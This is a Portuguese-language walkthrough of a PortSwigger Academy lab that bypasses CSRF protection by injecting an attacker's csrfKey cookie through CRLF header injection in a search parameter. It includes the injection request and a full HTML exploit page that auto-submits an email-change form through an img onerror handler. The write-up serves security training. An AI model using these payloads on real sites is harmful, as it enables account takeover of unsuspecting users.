# Lab 05 — CSRF Where Token Is Tied to Non-Session Cookie

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie
**Categoria:** CSRF

## Objetivo

Explorar CSRF injetando cookie do atacante na vítima via CRLF header injection.

## Vulnerabilidade

A aplicação usa dois cookies separados:
- `session` — vincula o usuário à sessão
- `csrfKey` — vincula o token CSRF (mas **não** está ligado à sessão)

Um par válido `csrfKey` + `csrf` de uma conta pode ser usado para atacar outra conta, desde que o cookie `csrfKey` do atacante seja injetado no navegador da vítima.

**Vetor de injeção de cookie:** A função de busca reflete o termo pesquisado no header `Set-Cookie` da resposta, permitindo injetar cookies via CRLF injection:

```
GET /?search=test%0d%0aSet-Cookie:%20csrfKey=CHAVE_DO_ATACANTE%3b%20SameSite=None
→ Resposta inclui:
Set-Cookie: csrfKey=CHAVE_DO_ATACANTE; SameSite=None
```

## Passos para resolver

1. Fazer login como `wiener:peter`
2. No Burp, capturar POST de mudança de e-mail e anotar valores de `csrfKey` (cookie) e `csrf` (parâmetro)
3. Testar CRLF injection na busca para confirmar injeção de cookie
4. Montar exploit com os valores do atacante e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <form id="csrf-form" method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
      <!-- Token CSRF obtido da conta do atacante (par com csrfKey abaixo) -->
      <input type="hidden" name="csrf" value="SEU_TOKEN_CSRF">
    </form>

    <!-- 
      Imagem que força a vítima a fazer requisição à rota de busca,
      injetando o cookie csrfKey do atacante no domínio alvo.
      Após carregar (com onerror pois a "imagem" não existe), 
      submete o formulário com o token do atacante.
    -->
    <img src="https://SEU-LAB-ID.web-security-academy.net/?search=x%0d%0aSet-Cookie:%20csrfKey=SEU_CSRF_KEY%3b%20SameSite=None"
         onerror="document.getElementById('csrf-form').submit()">
  </body>
</html>
```

## Por que funciona

A vulnerabilidade se dá em duas camadas. Primeiro, o endpoint de busca reflete o parâmetro de pesquisa diretamente em headers de resposta sem sanitizar caracteres CRLF (`\r\n`), permitindo injetar um header `Set-Cookie` arbitrário. Segundo, como o par `csrfKey`/`csrf` não está vinculado à sessão, o par do atacante é aceito para qualquer sessão. A tag `<img>` força a vítima a fazer a requisição que injeta o cookie `csrfKey` no domínio alvo, e o evento `onerror` submete o formulário com o token correspondente. O navegador inclui ambos os cookies (o `session` da vítima e o `csrfKey` injetado) na requisição POST, satisfazendo a validação do servidor.
